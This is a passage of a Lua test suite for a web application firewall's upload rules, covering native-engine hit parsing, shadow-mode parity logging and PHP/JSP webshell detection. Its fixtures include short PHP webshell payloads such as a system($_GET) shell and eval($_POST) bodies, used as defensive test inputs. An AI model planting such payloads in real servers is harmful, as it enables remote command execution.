-- Tests for the native WAF engine's reader in cfm_waf.lua (cfm-edge's
-- $cfm_waf_hits, NATIVE-WAF.md phase 1): the line's parser, the verdict
-- (with its fallbacks: no line, not done, a rule this worker did not load,
-- a challenge-resumed POST), and rule 416 under the source switch: shadow
-- logs a disagreement (kind=waf_parity) and the Lua decides; native takes the
-- engine's tag plus the Lua's Content-Type class; lua never asks. Then rule 402
-- in shadow, compared only past its Content-Type gate, with why= on its lines,
-- and rule 426, whose match past the window (past=1) is its own hit. Rule 415,
-- whose waivers stay in the Lua, before it. Rules 437 and 438, one detector and
-- two answers, then rules 434, 431 and 436. Then the
-- scored ones, 403 to 405, 412, 417 and 439, and last 401 and 414, by kind of name.
--
-- The lines are the module's format (cfm-edge modules/cfm_waf rules.rs
-- RuleSet::line).

local logged = {}
_G.ngx = {
  now           = function() return 1000 end,
  decode_base64 = function(_) return nil end,
  log           = function(_, ...) logged[#logged + 1] = table.concat({ ... }) end,
  ERR           = 0, WARN = 1, INFO = 2,
  ctx           = {},
  var           = {},
}

package.path = "configs/lua/?.lua;" .. package.path
local waf = require("cfm_waf")

local fails = 0
local function check(cond, msg)
  if cond then return end
  fails = fails + 1
  io.stderr:write("FAIL: " .. msg .. "\n")
end

local SHIPPED_426 = waf.get_config().rule_upload_content_whole -- before set_only
-- every rule ships at native; most of this file is about the other two
do
  local ships, sources = 0, waf.get_config().native_source
  for id in pairs(sources) do
    assert(sources[id] == "native", id .. " ships at native")
    sources[id], ships = "shadow", ships + 1
  end
  assert(ships == 138, ships)
end

local SET = "0123456789ab"
local LINE = "v=1 set=" .. SET .. " done=1 416:PHP_FILE;t=raw_head;o=0;past=0"
local NONE = "v=1 set=" .. SET .. " done=1"

-- ── The parser ───────────────────────────────────────────────────────────────
do
  local p = waf.native_parse(LINE)
  check(p and p.set == SET, "set parsed")
  check(p and p.hits[416] and p.hits[416].tag == "PHP_FILE" and p.hits[416].t == "raw_head"
        and next(p.past) == nil and next(p.nr) == nil, "416 hit parsed")
  local q = waf.native_parse("v=1 set=" .. SET .. " done=1 9:X;t=header;k=x-a;o=3;past=1")
  check(q and q.past[9] and q.past[9].t == "header" and q.hits[9] == nil, "past=1 and a key: not a hit of the rule")
  check(q and q.past[9].k == "x-a" and q.past[9].o == 3, "its key and offset")
  check(p and p.hits[416].k == nil and p.hits[416].o == 0, "no key")
  -- an id may stand once on each side of the window
  q = waf.native_parse(NONE .. " 9:IN;t=raw;o=3;past=0 9:FAR;t=raw;o=40000;past=1")
  check(q and q.hits[9].tag == "IN" and q.past[9].tag == "FAR", "one hit inside, one past")
  -- nr=: the rules not reported, first after done=1
  q = waf.native_parse(NONE .. " nr=402")
  check(q and q.nr[402] and not q.nr[416] and next(q.hits) == nil, "nr= alone")
  q = waf.native_parse(NONE .. " nr=402,10044 416:PHP_FILE;t=raw_head;o=0;past=0")
  check(q and q.nr[402] and q.nr[10044] and q.hits[416].tag == "PHP_FILE", "nr= and a hit")
  check(waf.native_parse(NONE).hits[416] == nil, "a done line without hits")
  for _, bad in ipairs({ "", "v=1 set=" .. SET, "v=1 set=zz done=1", "v=2 set=" .. SET .. " done=1" }) do
    check(waf.native_parse(bad) == nil, "refused: " .. bad)
  end
  -- strict: anything after done=1 that is not a hit is malformed, never a miss
  for _, bad in ipairs({ LINE .. " 416:PHP_FILE;t=raw_head;o=0;past=0", NONE .. " budget=1",
                         NONE .. " 416:php_file;t=raw_head;o=0;past=0", NONE .. " 416:PHP_FILE;o=0;past=0",
                         NONE .. " 416:PHP_FILE;t=raw_head", NONE .. " 416:PHP_FILE;t=raw_head;o=0;past=2",
                         NONE .. " 9:A;t=raw;o=1;past=1 9:B;t=raw;o=2;past=1",
                         NONE .. " nr=", NONE .. " nr=,402", NONE .. " nr=402,", NONE .. " nr=402,,416",
                         NONE .. " nr=402,402", NONE .. " nr=x", NONE .. " nr=402;416", NONE .. " nr=402 nr=416",
                         LINE .. " nr=402", NONE .. " nr=416 416:PHP_FILE;t=raw_head;o=0;past=0" }) do
    local q, why = waf.native_parse(bad)
    check(q == nil and why == "malformed", "malformed: " .. bad .. " (" .. tostring(why) .. ")")
  end
  check(waf.native_parse(nil) == nil, "nil")
end

-- ── The verdict ──────────────────────────────────────────────────────────────
local function yes(set, _, id) return (set == SET and id == 416) and 1 or 0 end
local function no() return 0 end
do
  local v, t = waf.native_verdict(416, LINE, yes)
  check(v == "hit" and t == "PHP_FILE", "hit")
  check(waf.native_verdict(416, NONE, yes) == "miss", "miss")
  local _, why = waf.native_verdict(416, LINE, no)
  check(why == "not_loaded", "a rule this worker did not load: the Lua decides (" .. tostring(why) .. ")")
  _, why = waf.native_verdict(416, nil, yes)
  check(why == "no_line", "no line")
  _, why = waf.native_verdict(416, "v=1 set=" .. SET, yes)
  check(why == "not_done", "not done")
  local q = waf.native_parse(NONE .. " 7:A;t=file_sha256;o=0;past=0")
  check(q and q.hits[7].t == "file_sha256", "a digit in a target's name")
  -- nr=: only the rules it names go to the Lua
  v, why = waf.native_verdict(416, NONE .. " nr=402,416", yes)
  check(v == nil and why == "nr", "a rule in nr=: the Lua decides")
  check(waf.native_verdict(416, NONE .. " nr=402", yes) == "miss", "another rule's nr=: this one's miss stands")
  _, why = waf.native_verdict(416, NONE .. " nr=416", no)
  check(why == "not_loaded", "not loaded comes before nr=")
  -- a match past the window is not the rule's hit
  local far
  v, t, far = waf.native_verdict(416, NONE .. " 416:PHP_FILE;t=raw;o=40000;past=1", yes)
  check(v == "miss" and t == nil and far == "PHP_FILE", "past=1 alone: a miss, its tag apart")
  v, t, far = waf.native_verdict(416, LINE .. " 416:FAR;t=raw;o=40000;past=1", yes)
  check(v == "hit" and t == "PHP_FILE" and far == "FAR", "a hit inside and one past")
  -- the window's part not read, a match past it found
  v, why, far = waf.native_verdict(416, NONE .. " nr=416 416:FAR;t=raw;o=40000;past=1", yes)
  check(v == nil and why == "nr" and far == "FAR", "nr= and past=1: the Lua decides, the past one is told")
  ngx.ctx.cfm_resumed_post = true
  _, why = waf.native_verdict(416, LINE, yes)
  check(why == "resumed", "a challenge-resumed POST: the line describes nothing")
  ngx.ctx.cfm_resumed_post = nil
end

-- ── Rule 416 under the source switch ─────────────────────────────────────────
local function set_only(map)
  local snap = waf.get_config()
  for k, _ in pairs(snap) do
    if k:sub(1, 5) == "rule_" then waf.set_rule(k, "disabled") end
  end
  for k, m in pairs(map) do waf.set_rule(k, m) end
end
set_only({ rule_php_file_body = "logonly" })

local function upload(ct, body)
  return { uri = "/up.php", args = "", method = "POST", raw_uri = "/up.php", host = "www.example.gr",
           ip = "194.36.27.8", cookie = "", body = body,
           headers = { host = "www.example.gr", ["content-type"] = ct,
                       ["user-agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0" } }
end
local SHELL = "<?php system($_GET['c']);"
local B = "WAF_PHP_WEBSHELL_BODY:BODY_IS_"
local cfg = waf.get_config()
check(cfg.native_source and cfg.native_source[416] == "shadow", "416 in shadow")

waf._native_set_loaded(yes)
local function parity_lines()
  local n = 0
  for _, l in ipairs(logged) do if l:find("kind=waf_parity ", 1, true) then n = n + 1 end end
  return n
end

-- shadow, both agree: the Lua's tag, nothing logged
ngx.var.cfm_waf_hits = LINE
local _, reason = waf.check(upload("application/octet-stream", SHELL))
check(reason == B .. "PHP_FILE_OCTET", "shadow, agree: " .. tostring(reason))
check(parity_lines() == 0, "shadow, agree: no parity line")

-- shadow, the engine misses: the Lua still decides, one parity line
ngx.var.cfm_waf_hits = NONE
_, reason = waf.check(upload("application/octet-stream", SHELL))
check(reason == B .. "PHP_FILE_OCTET", "shadow, native misses: the Lua decides")
check(parity_lines() == 1, "shadow, native misses: one parity line")
check(logged[#logged]:find("rule=416 lua=PHP_FILE_OCTET native=- host=www.example.gr uri=/up.php request_id=-", 1, true) ~= nil,
      "the parity line: " .. tostring(logged[#logged]))

-- a client's host / uri cannot forge or split the line (\ and bytes >= 0x80 too)
do
  local c = upload("application/octet-stream", SHELL)
  c.uri = "/a b\\x0A\n\128.php"
  waf.check(c)
  check(logged[#logged]:find("uri=/a\\x20b\\x5Cx0A\\x0A\\x80.php", 1, true) ~= nil,
        "escaped uri: " .. tostring(logged[#logged]))
end

-- shadow, the engine hits where the Lua does not: the Lua decides (no hit)
ngx.var.cfm_waf_hits = LINE
local hit = waf.check(upload("application/octet-stream", "hello"))
check(hit ~= true, "shadow, native-only hit: the Lua decides")
check(parity_lines() == 3, "shadow, native-only hit: a parity line")

-- native: the engine decides, the class is the Lua's
cfg.native_source[416] = "native"
ngx.var.cfm_waf_hits = LINE
_, reason = waf.check(upload("text/plain", "hello"))
check(reason == B .. "PHP_FILE_TEXT", "native: the engine's kind, the Lua's class: " .. tostring(reason))
ngx.var.cfm_waf_hits = NONE
hit = waf.check(upload("application/octet-stream", SHELL))
check(hit ~= true, "native: the engine's miss decides")
-- native, but the hits cannot speak for the body: the Lua twin decides
ngx.var.cfm_waf_hits = nil
_, reason = waf.check(upload("application/octet-stream", SHELL))
check(reason == B .. "PHP_FILE_OCTET", "native, no line: the Lua twin")
waf._native_set_loaded(no)
ngx.var.cfm_waf_hits = NONE
_, reason = waf.check(upload("application/octet-stream", SHELL))
check(reason == B .. "PHP_FILE_OCTET", "native, not loaded: the Lua twin")
waf._native_set_loaded(yes)
ngx.ctx.cfm_resumed_post = true
_, reason = waf.check(upload("application/octet-stream", SHELL))
check(reason == B .. "PHP_FILE_OCTET", "native, resumed POST: the Lua twin")
ngx.ctx.cfm_resumed_post = nil

-- native, a match past the window only: never 416's block, and nr= is the
-- Lua twin's
ngx.var.cfm_waf_hits = NONE .. " 416:PHP_FILE;t=raw;o=40000;past=1"
hit = waf.check(upload("text/plain", "hello"))
check(hit ~= true, "native, past=1 only: not the rule's hit")
ngx.var.cfm_waf_hits = NONE .. " nr=416 416:PHP_FILE;t=raw;o=40000;past=1"
_, reason = waf.check(upload("application/octet-stream", SHELL))
check(reason == B .. "PHP_FILE_OCTET", "native, nr=416: the Lua twin")

-- a vhost that excludes 416 (or runs critical_only): nothing compared
do
  local before = parity_lines()
  ngx.var.cfm_waf_hits = NONE
  local c = upload("application/octet-stream", SHELL)
  c.skip_rule_ids = { [416] = true }
  waf.check(c)
  local c2 = upload("application/octet-stream", SHELL)
  c2.critical_only = true
  waf.check(c2)
  check(parity_lines() == before, "skipped / critical_only: no parity line")
end

-- lua: the engine is never asked
cfg.native_source[416] = "lua"
local before = parity_lines()
ngx.var.cfm_waf_hits = NONE
_, reason = waf.check(upload("application/octet-stream", SHELL))
check(reason == B .. "PHP_FILE_OCTET" and parity_lines() == before, "lua: as before")
cfg.native_source[416] = "shadow"

-- the multipart leg in shadow: the engine's kind plus the Lua's class
-- MULTIPART agrees with the Lua's tag; an engine miss is a disagreement
do
  waf._native_set_loaded(yes)
  local before = parity_lines()
  ngx.var.cfm_waf_hits = LINE
  local _, r = waf.check(upload("multipart/mixed; boundary=x", SHELL))
  check(r == B .. "PHP_FILE_MULTIPART" and parity_lines() == before, "multipart leg, agree: " .. tostring(r))
  ngx.var.cfm_waf_hits = NONE
  _, r = waf.check(upload("multipart/mixed; boundary=x", SHELL))
  check(r == B .. "PHP_FILE_MULTIPART" and parity_lines() == before + 1, "multipart leg, native misses: a parity line")
end

-- the summary: every comparison and every reason counted, one line per
-- window per rule once the window ends
do
  local S = waf._native_summary
  local c = S.by_id[416] or {}
  check((c.compared or 0) >= 4 and (c.differ or 0) >= 2 and (c.agree or 0) >= 1,
        "counted: compared " .. tostring(c.compared) .. " agree " .. tostring(c.agree) .. " differ " .. tostring(c.differ))
  -- exact: the comparisons above, by side (a case added there moves these)
  check(c.agree + c.differ == c.compared and c.both_hit == 2 and c.lua_only == 3 and c.native_only == 2 and c.lua_skipped == 1,
        "hits by side: both " .. tostring(c.both_hit) .. " lua " .. tostring(c.lua_only) ..
        " native " .. tostring(c.native_only))
  check(c.nr == 1 and c.past == 2, "nr and past counted: " .. tostring(c.nr) .. " " .. tostring(c.past))
  check((c.no_line or 0) >= 1 and (c.not_loaded or 0) >= 1 and (c.resumed or 0) >= 1, "the reasons counted")
  ngx.now = function() return 1000 + 300 end
  ngx.var.cfm_waf_hits = LINE
  waf._native_set_loaded(yes)
  waf.check(upload("application/octet-stream", SHELL))
  local found
  for _, l in ipairs(logged) do
    if l:find("kind=waf_parity_summary v=1 rule=416 window=300 start=900 compared=", 1, true) then found = l end
  end
  check(found ~= nil and found:find(" no_line=%d+ not_done=0 not_loaded=%d+ no_ffi=0 resumed=%d+ malformed=0 nr=1 both_hit=%d+ lua_only=%d+ native_only=%d+ past=2 lua_skipped=1$") ~= nil,
        "the summary line: " .. tostring(found))
  check((S.by_id[416] or {}).compared == 1, "a new window starts from zero")
end

-- ── Rule 402 in shadow ───────────────────────────────────────────────────────
do
  check(cfg.native_source[402] == "shadow", "402 in shadow")
  set_only({ rule_upload_content = "block" })
  waf._native_set_loaded(function(set, _, id) return (set == SET and (id == 402 or id == 416)) and 1 or 0 end)
  ngx.now = function() return 9000 end
  local function hit402(tag) return NONE .. " 402:" .. tag .. ";t=raw;o=0;past=0" end
  local function form(parts, ct)
    local b = {}
    for _, p in ipairs(parts) do
      b[#b + 1] = "--b\r\nContent-Disposition: form-data; " .. p[1] .. "\r\n\r\n" .. p[2] .. "\r\n"
    end
    return upload(ct or "multipart/form-data; boundary=b", table.concat(b) .. "--b--\r\n")
  end
  local FILE = 'name="f"; filename="a.jpg"'
  local function ask(line, c)
    ngx.var.cfm_waf_hits = line
    local n = parity_lines()
    local h, r = waf.check(c)
    local added = parity_lines() - n
    return h and r or nil, added, added > 0 and logged[#logged] or ""
  end
  local C = function() return waf._native_summary.by_id[402] or {} end
  local PHP, SG = "WAF_UPLOAD_CONTENT:UPLOAD_PHP_TAG", "WAF_UPLOAD_CONTENT:UPLOAD_PHP_SUPERGLOBAL"

  local r, n = ask(hit402("UPLOAD_PHP_TAG"), form({ { FILE, "<?php x" } }))
  check(r == PHP and n == 0 and C().both_hit == 1, "402, both hit: " .. tostring(r))
  r, n = ask(NONE, form({ { FILE, "hello" } }))
  check(r == nil and n == 0 and C().compared == 2 and C().agree == 2, "402, both miss")
  -- the engine alone: no hit, one line, and why= says what the Lua read
  local l
  r, n, l = ask(hit402("UPLOAD_PHP_TAG"), form({ { FILE, "hello" } }))
  check(r == nil and n == 1 and C().native_only == 1, "402, native only: the Lua decides")
  check(l:find("rule=402 lua=- native=UPLOAD_PHP_TAG ", 1, true) and
        l:find(" request_id=%- why=ct:form,ctl:1,len:%d+,files:1,joined:0$"), "402, native only: " .. l)
  -- the Lua alone: it decides
  r, n, l = ask(NONE, form({ { FILE, "<?php x" } }))
  check(r == PHP and n == 1 and l:find(",php:%d+$"), "402, Lua only: " .. l)
  r, n, l = ask(NONE, form({ { FILE, "<?=system('id')" } }))
  check(r == PHP and n == 1 and l:find(",short:1$"), "402, a short echo: " .. l)
  -- the expected classes, each with its own mark: no filename, a name PHP refuses
  r, n, l = ask(NONE, form({ { FILE, "x" }, { 'name="g"; filename=""', "<? eval($_POST[1]);" } }))
  check(r == SG and n == 1 and l:find(",part:2@%d+,fn:empty,name:ok$"), "402, a part without a filename: " .. l)
  r, n, l = ask(NONE, form({ { 'name="a]"; filename="a"', "x" }, { FILE, "<? eval($_POST[1]);" } }))
  check(r == SG and n == 1 and l:find(",part:2@%d+,fn:set,name:bad$"), "402, behind a refused name: " .. l)
  -- another tag: two hits, and a disagreement
  local both = C().both_hit
  r, n, l = ask(hit402("UPLOAD_IMAGEMAGICK_MVG"), form({ { 'name="g"; filename=""', "<? $_GET push graphic-context" } }))
  check(r == SG and n == 1 and C().both_hit == both + 1 and l:find(",mvg:%d+,part:1@"), "402, another tag: " .. l)
  -- the media type PHP reads is not multipart, though 402's gate passes
  r, n, l = ask(NONE, form({ { FILE, "<?php x" } }, "text/plain; x=multipart/form-data; boundary=b"))
  check(r == PHP and n == 1 and l:find("why=ct:other,", 1, true), "402, another media type: " .. l)
  -- an empty first Content-Type line
  local c = form({ { FILE, "<?php x" } })
  c.headers["content-type"] = { "", "multipart/form-data; boundary=b" }
  r, n, l = ask(NONE, c)
  check(r == PHP and n == 1 and l:find("why=ct:form,ctl:2,ctl1:empty,", 1, true), "402, an empty first line: " .. l)
  -- the other marks: a JSP opener; two readings joined (more files than PHP's
  -- default limit), the part's number above it; code past the 2 KB is no part
  r, n, l = ask(NONE, form({ { FILE, "<jsp:x" } }))
  check(n == 1 and l:find(",joined:0,jsp:%d+$"), "402, a JSP opener: " .. l)
  local many = {}
  for i = 1, 21 do many[i] = { 'name="f"; filename="a"', i == 21 and "<? $_GET" or "" } end
  r, n, l = ask(NONE, form(many))
  check(r == SG and n == 1 and l:find(",files:42,joined:1,part:21@%d+,fn:set,name:ok$"), "402, 21 files: " .. l)
  r, n, l = ask(hit402("UPLOAD_PHP_TAG"), form({ { FILE, ("."):rep(2048) }, { FILE, "<? $_GET" } }))
  check(r == nil and n == 1 and l:find(",files:2,joined:0$"), "402, code past 2 KB is not named: " .. l)
  -- why= holds numbers and fixed words only, never the body's or a name's bytes
  r, n, l = ask(NONE, form({ { 'name="zzname"; filename="zzfile"', "<? zzbody $_GET" } }))
  check(n == 1 and not l:find("zz", 1, true), "402, no byte of the body in the line: " .. l)

  -- the engine had no parts (cfm_body off): the Lua's, counted, no line
  local cmp = C().compared
  r, n = ask(NONE .. " nr=402", form({ { FILE, "<?php x" } }))
  check(r == PHP and n == 0 and C().nr == 1 and C().compared == cmp, "402, nr=402")
  -- an engine 1 (402 left out), a resumed POST, an older edge
  waf._native_set_loaded(yes)
  r, n = ask(NONE, form({ { FILE, "<?php x" } }))
  check(r == PHP and n == 0 and C().not_loaded == 1, "402, engine 1")
  waf._native_set_loaded(function() return 1 end)
  ngx.ctx.cfm_resumed_post = true
  r, n = ask(NONE, form({ { FILE, "<?php x" } }))
  check(r == PHP and n == 0 and C().resumed == 1, "402, a resumed POST")
  ngx.ctx.cfm_resumed_post = nil
  r, n = ask(nil, form({ { FILE, "<?php x" } }))
  check(r == PHP and n == 0 and C().no_line == 1, "402, no line")
  -- not compared: outside the Content-Type gate, an exclude, critical_only,
  -- a plugin upload in wp-admin (402 stands down there)
  local before = C().compared
  r = ask(NONE, form({ { FILE, "<?php x" } }, "application/x-www-form-urlencoded"))
  check(r == nil and C().compared == before, "402, no multipart: not compared")
  c = form({ { FILE, "<?php x" } }); c.skip_rule_ids = { [402] = true }
  r, n = ask(NONE, c)
  check(r == nil and n == 0 and C().compared == before, "402, excluded")
  c = form({ { FILE, "<?php x" } }); c.critical_only = true
  r, n = ask(NONE, c)
  check(r == nil and n == 0 and C().compared == before, "402, critical_only")
  c = form({ { FILE, "<?php x" } }); c.uri, c.args = "/wp-admin/update.php", "action=upload-plugin"
  r, n = ask(NONE, c)
  check(r == nil and n == 0 and C().compared == before, "402, a plugin upload")

  -- a fault in why() costs the token, never the request
  local det = require("cfm_waf_detectors")
  local why = det.upload_content_why
  det.upload_content_why = function() error("x") end
  r, n, l = ask(NONE, form({ { FILE, "<?php x" } }))
  det.upload_content_why = why
  check(r == PHP and n == 1 and l:sub(-10) == " why=error", "402, a fault in why(): " .. l)

  -- 30 lines a minute per rule: a flood of 402's hides none of 416's
  ngx.now = function() return 9060 end
  local total = 0
  for _ = 1, 40 do local _, k = ask(NONE, form({ { FILE, "<?php x" } })); total = total + k end
  check(total == 30, "402, at most 30 lines a minute: " .. total)
  set_only({ rule_php_file_body = "logonly" })
  _, n = ask(NONE, upload("application/octet-stream", SHELL))
  check(n == 1, "416 still has its line")
end

-- ── Rule 415 in shadow ───────────────────────────────────────────────────────
do
  local det = require("cfm_waf_detectors")
  check(cfg.native_source[415] == "shadow", "415 ships in shadow")
  set_only({ rule_upload_content_deep = "block" })
  waf._native_set_loaded(function(set) return set == SET and 1 or 0 end)
  local minute = 100
  local function form(parts, ct)
    local b = {}
    for _, p in ipairs(parts) do
      b[#b + 1] = "--b\r\nContent-Disposition: form-data; " .. p[1] .. "\r\n\r\n" .. p[2] .. "\r\n"
    end
    return upload(ct or "multipart/form-data; boundary=b", table.concat(b) .. "--b--\r\n")
  end
  local function hit415(tag) return NONE .. " 415:" .. tag .. ";t=file;k=f;o=0;past=0" end
  local C = function() return waf._native_summary.by_id[415] or {} end
  -- the reason of one check, how many parity lines it wrote and the last one; the
  -- counts C() are this check's alone
  local function ask(line, c)
    minute = minute + 1
    ngx.now = function() return minute * 300 end
    waf._native_summary.by_id[415] = nil
    ngx.var.cfm_waf_hits = line
    local n = parity_lines()
    local h, r = waf.check(c)
    local added = parity_lines() - n
    return h and r or nil, added, added > 0 and logged[#logged] or ""
  end
  local W, DEEP, CHANCE, JSP = "WAF_UPLOAD_CONTENT:", "UPLOAD_PHP_TAG_DEEP", "UPLOAD_PHP_TAG_CHANCE", "UPLOAD_JSP_TAG_DEEP"
  local FILE = 'name="f"; filename="a.JPG"'
  local JPG = "\255\216\255"
  local BYTES = JPG .. "<?abc(\255" -- a call as far as the check reads, no statement
  local function roundcube(c)
    c.host, c.raw_uri, c.args = "webmail.example.gr", "/cpsess1/3rdparty/roundcube/?_action=upload", "_action=upload"
    return c
  end

  -- both hit: compared without the extension, which the reason keeps
  local r, n, l = ask(hit415(DEEP), form({ { FILE, ("."):rep(3000) .. "<?php x" } }))
  check(r == W .. DEEP .. ":jpg" and n == 0 and C().both_hit == 1 and C().agree == 1, "415, both hit: " .. tostring(r))
  r, n = ask(hit415(JSP), form({ { FILE, "<jsp:x" } }))
  check(r == W .. JSP .. ":jpg" and n == 0 and C().agree == 1, "415, both a JSP")
  r, n = ask(NONE, form({ { FILE, "hello" } }))
  check(r == nil and n == 0 and C().agree == 1 and C().both_hit == nil, "415, both miss")
  -- a short tag only chance put there blocks on an ordinary endpoint
  r, n = ask(hit415(CHANCE), form({ { FILE, BYTES } }))
  check(r == W .. DEEP .. ":jpg" and n == 0 and C().both_hit == 1, "415, chance counts here: " .. tostring(r))
  -- and not in Roundcube: the Lua lets it go, and both saw it
  r, n = ask(hit415(CHANCE), roundcube(form({ { FILE, BYTES } })))
  check(r == nil and n == 0 and C().both_hit == 1 and C().agree == 1, "415, let go and seen by both")
  -- the Lua blocks on code and the engine saw only chance bytes: it missed the
  -- code, though the Lua's tag is the one a chance match gets
  r, n, l = ask(hit415(CHANCE), form({ { FILE, JPG .. "<?$a=f();" } }))
  check(r == W .. DEEP .. ":jpg" and n == 1 and C().differ == 1 and l:find("lua=" .. DEEP .. " native=" .. CHANCE .. " ", 1, true),
    "415, code the engine took for chance: " .. l)
  r, n, l = ask(hit415(CHANCE), roundcube(form({ { FILE, BYTES }, { FILE, "<?php x" } })))
  check(r == W .. DEEP .. ":jpg" and n == 1 and C().differ == 1, "415, let go, then code the engine missed: " .. l)
  -- let go by the Lua, and the engine saw nothing, or code: it says so
  r, n, l = ask(NONE, roundcube(form({ { FILE, BYTES } })))
  check(r == nil and n == 1 and C().lua_only == 1 and l:find("rule=415 lua=" .. CHANCE .. " native=- ", 1, true),
    "415, let go and not seen: " .. l)
  r, n, l = ask(hit415(DEEP), roundcube(form({ { FILE, BYTES } })))
  check(r == nil and n == 1 and l:find("lua=" .. CHANCE .. " native=" .. DEEP .. " ", 1, true), "415, let go, code there: " .. l)
  -- a file let go hides no other one's hit, and is no tag then
  r, n = ask(hit415(DEEP), roundcube(form({ { FILE, BYTES }, { FILE, "<?php x" } })))
  check(r == W .. DEEP .. ":jpg" and n == 0, "415, let go, then code")
  r, n = ask(hit415(JSP), roundcube(form({ { FILE, BYTES .. "<jsp:x" } })))
  check(r == W .. JSP .. ":jpg" and n == 0, "415, let go, then a JSP in the same file")

  -- WordPress's media upload goes file by file: every file must have a media
  -- extension, and the engine's _CHANCE names one file. The Lua decides.
  local function media(second)
    local c = form({ { 'name="_wpnonce"', "1" }, { 'name="async-upload"; filename="a.jpg"', BYTES },
                     { 'name="g"; filename="' .. second .. '"', BYTES } })
    c.uri, c.raw_uri = "/wp-admin/async-upload.php", "/wp-admin/async-upload.php"
    c.headers["cookie"] = "wordpress_logged_in_x=1"
    return c
  end
  r, n = ask(hit415(CHANCE), media("b.png"))
  check(r == nil and n == 0 and C().both_hit == 1, "415, media files only: " .. tostring(r))
  r, n = ask(hit415(CHANCE), media("b.xyz"))
  check(r == W .. DEEP .. ":xyz" and n == 0 and C().both_hit == 1, "415, not every file a media file: " .. tostring(r))
  cfg.native_source[415] = "native"
  r = ask(hit415(CHANCE), media("b.xyz"))
  check(r == W .. DEEP .. ":xyz", "415, source native: the Lua still decides")
  r, n = ask(NONE, form({ { FILE, "<?php x" } }))
  check(r == nil and n == 0 and C().lua_skipped == 1 and C().compared == nil, "415, source native, the engine clean: " .. tostring(r))
  r = ask(hit415(DEEP), form({ { FILE, "hello" } }))
  check(r == nil, "415, source native, the engine alone: no hit")
  cfg.native_source[415] = "shadow"

  -- one side alone, with how the Lua read it
  r, n, l = ask(hit415(CHANCE), form({ { FILE, "hello" } }))
  check(r == nil and n == 1 and C().native_only == 1 and l:find("lua=- native=" .. CHANCE .. " ", 1, true)
        and l:find(" why=ct:form,ctl:1,len:%d+,files:1,joined:0$"), "415, native only: " .. l)
  r, n, l = ask(NONE, form({ { FILE, "x" }, { FILE, "<?php x" } }))
  check(r == W .. DEEP .. ":jpg" and n == 1 and C().lua_only == 1 and l:find(",files:2,joined:0,php:2@%d+/set/ok$"),
    "415, Lua only: " .. l)
  -- the expected classes: a chance opener in front of a JSP, two files, a part
  -- PHP does not store
  r, n, l = ask(hit415(JSP), form({ { FILE, BYTES .. "<jsp:x" } }))
  check(r == W .. DEEP .. ":jpg" and n == 1 and C().both_hit == 1
        and l:find("lua=" .. DEEP .. " native=" .. JSP .. " ", 1, true)
        and l:find(",chance:1@(%d+)/set/ok,jsp:1@%1/set/ok$"), "415, chance and a JSP: " .. l)
  r, n, l = ask(hit415(DEEP), form({ { FILE, "<jsp:x" }, { FILE, "<?php x" } }))
  check(r == W .. JSP .. ":jpg" and n == 1 and l:find(",php:2@%d+/set/ok,jsp:1@%d+/set/ok$"), "415, two files: " .. l)
  r, n, l = ask(NONE, form({ { 'name="f"; filename=""', "<?php x" } }))
  check(r == W .. DEEP .. ":none" and n == 1 and l:find(",php:1@%d+/empty/ok$"), "415, no filename: " .. l)
  r, n, l = ask(NONE, form({ { 'name="a]"; filename="a"', "x" }, { FILE, "<?=system('id')" } }))
  check(n == 1 and l:find(",short:2@%d+/set/bad$"), "415, behind a refused name: " .. l)
  -- code and chance apart: chance let go in file 1, code in a part PHP drops
  r, n, l = ask(hit415(CHANCE), roundcube(form({ { FILE, BYTES }, { 'name="f"; filename=""', "<?=system('id')" } })))
  check(r == W .. DEEP .. ":none" and n == 1 and l:find(",short:2@%d+/empty/ok,chance:1@%d+/set/ok$"),
    "415, chance, then code PHP does not store: " .. l)
  -- the first file with each opener is the one named
  r, n, l = ask(NONE, form({ { FILE, BYTES }, { FILE, BYTES }, { FILE, "<?php x" }, { FILE, "<?php x" } }))
  check(n == 1 and l:find(",php:3@%d+/set/ok,chance:1@%d+/set/ok$"), "415, the first php and chance: " .. l)
  r, n, l = ask(NONE, form({ { FILE, "<?=f();" }, { FILE, "<?=f();" }, { FILE, "<jsp:x" }, { FILE, "<jsp:x" } }))
  check(n == 1 and l:find(",short:1@%d+/set/ok,jsp:3@%d+/set/ok$"), "415, the first short and jsp: " .. l)
  r, n, l = ask(hit415(DEEP), form({ { FILE, ("."):rep(16384) .. "<?php x" } }))
  check(r == nil and n == 1 and l:find(",files:1,joined:0$"), "415, a file that goes past 16 KB: " .. l)
  r, n, l = ask(hit415(DEEP), form({ { FILE, ("."):rep(16384) }, { FILE, "<?php x" } }))
  check(r == nil and n == 1 and l:find(",files:2,joined:0$"), "415, past 16 KB is not named: " .. l)
  r, n, l = ask(NONE, form({ { 'name="zzname"; filename="zzfile.zze"', "<?php zzbody" } }))
  check(n == 1 and not l:find("zz", 1, true), "415, no byte of the body in the line: " .. l)
  local why = det.upload_content_deep_why
  det.upload_content_deep_why = function() error("x") end
  r, n, l = ask(NONE, form({ { FILE, "<?php x" } }))
  det.upload_content_deep_why = why
  check(r == W .. DEEP .. ":jpg" and n == 1 and l:sub(-10) == " why=error", "415, a fault in why(): " .. l)

  -- not compared, and the Lua as before: another reach than the engine's 16 KB (a
  -- type beside multipart in the Content-Type, an operator's budget)
  local function apart(line, c, what)
    local rr, nn = ask(line, c)
    check(nn == 0 and next(C()) == nil, "415, not compared: " .. what)
    return rr
  end
  local PHP = { { FILE, "<?php x" } }
  check(det.upload_content_deep_compared({ ["content-type"] = "multipart/form-data; boundary=b" }), "415, 16 KB")
  r = apart(NONE, form(PHP, "multipart/form-data; boundary=b; x=application/json"), "a JSON type too")
  check(r == W .. DEEP .. ":jpg", "415, a JSON type too: the Lua's hit")
  local budget = cfg.body_scan_budget.multipart
  cfg.body_scan_budget.multipart = 8192
  r = apart(NONE, form(PHP), "an operator's budget")
  check(r == W .. DEEP .. ":jpg", "415, an operator's budget: the Lua's hit")
  cfg.body_scan_budget.multipart = budget
  -- the most of a body cfm.lua hands over (32 KB here) is below what the engine reads
  local bytes = det.NATIVE_415_BYTES
  det.NATIVE_415_BYTES, cfg.body_scan_budget.multipart = 65536, 65536
  r = apart(NONE, form(PHP), "a lower body cap")
  check(r == W .. DEEP .. ":jpg", "415, a lower body cap: the Lua's hit")
  det.NATIVE_415_BYTES, cfg.body_scan_budget.multipart = 32768, 32768
  check(det.upload_content_deep_compared({ ["content-type"] = "multipart/form-data; boundary=b" }), "415, the cap itself")
  det.NATIVE_415_BYTES, cfg.body_scan_budget.multipart = bytes, budget
